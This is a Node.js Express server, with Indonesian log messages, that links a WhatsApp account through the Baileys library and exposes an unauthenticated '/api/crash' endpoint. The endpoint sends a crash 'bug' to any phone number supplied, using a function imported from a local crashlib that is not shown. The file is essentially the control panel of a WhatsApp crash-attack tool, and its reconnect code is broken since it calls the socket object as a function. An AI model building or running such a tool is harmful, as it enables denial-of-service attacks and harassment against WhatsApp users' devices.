const express = require("express");
const fs = require("fs");
const { makeWASocket, useMultiFileAuthState, DisconnectReason, generateWAMessageFromContent } = require("@whiskeysockets/baileys");
const qrcode = require("qrcode-terminal");
const { UiCallCrashBlank } = require("./crashlib");

const app = express();
const PORT = process.env.PORT || 3000;

app.use(express.json());
app.use(express.static("public"));

// Load & Save Users
const loadUsers = () => JSON.parse(fs.readFileSync("./users.json", "utf8"));
const saveUsers = (data) => fs.writeFileSync("./users.json", JSON.stringify(data, null, 2));

// Baileys Socket
let sock;
(async () => {
  const { state, saveCreds } = await useMultiFileAuthState("./sess");
  sock = makeWASocket({
    auth: state,
    printQRInTerminal: false,
    defaultQueryTimeoutMs: 60000
  });

  sock.ev.on("creds.update", saveCreds);
  sock.ev.on("connection.update", (update) => {
    const { connection, lastDisconnect, qr } = update;
    if (qr) {
      console.log("Scan QR di bawah ini:");
      qrcode.generate(qr, { small: true });
    }
    if (connection === "close") {
      const shouldReconnect = lastDisconnect?.error?.output?.statusCode !== DisconnectReason.loggedOut;
      if (shouldReconnect) {
        console.log("Menghubungkan ulang...");
        setTimeout(() => sock(), 5000);
      }
    } else if (connection === "open") {
      console.log("✅ WhatsApp terkoneksi!");
    }
  });
})();

// API Routes
app.post("/api/add-user", (req, res) => {
  const { phone, role } = req.body;
  const users = loadUsers();
  users.push({ phone, role });
  saveUsers(users);
  res.json({ success: true, message: "User added." });
});

app.post("/api/add-admin", (req, res) => {
  const { phone } = req.body;
  const users = loadUsers();
  users.push({ phone, role: "admin" });
  saveUsers(users);
  res.json({ success: true, message: "Admin added." });
});

app.post("/api/change-role", (req, res) => {
  const { phone, newRole } = req.body;
  const users = loadUsers();
  const user = users.find(u => u.phone === phone);
  if (user) {
    user.role = newRole;
    saveUsers(users);
    res.json({ success: true, message: "Role updated." });
  } else {
    res.status(404).json({ success: false, message: "User not found." });
  }
});

// Crash Endpoint
app.post("/api/crash", async (req, res) => {
  const { target } = req.body;
  if (!target) return res.status(400).json({ success: false, message: "Target number is required." });
  if (!sock) return res.status(500).json({ success: false, message: "WhatsApp belum terkoneksi." });

  try {
    await UiCallCrashBlank(sock, target);
    res.json({ success: true, message: `Bug terkirim ke ${target}` });
  } catch (err) {
    res.status(500).json({ success: false, message: "Gagal kirim bug", error: err.message });
  }
});

app.listen(PORT, () => console.log(`🚀 Server running on http://localhost:${PORT}`));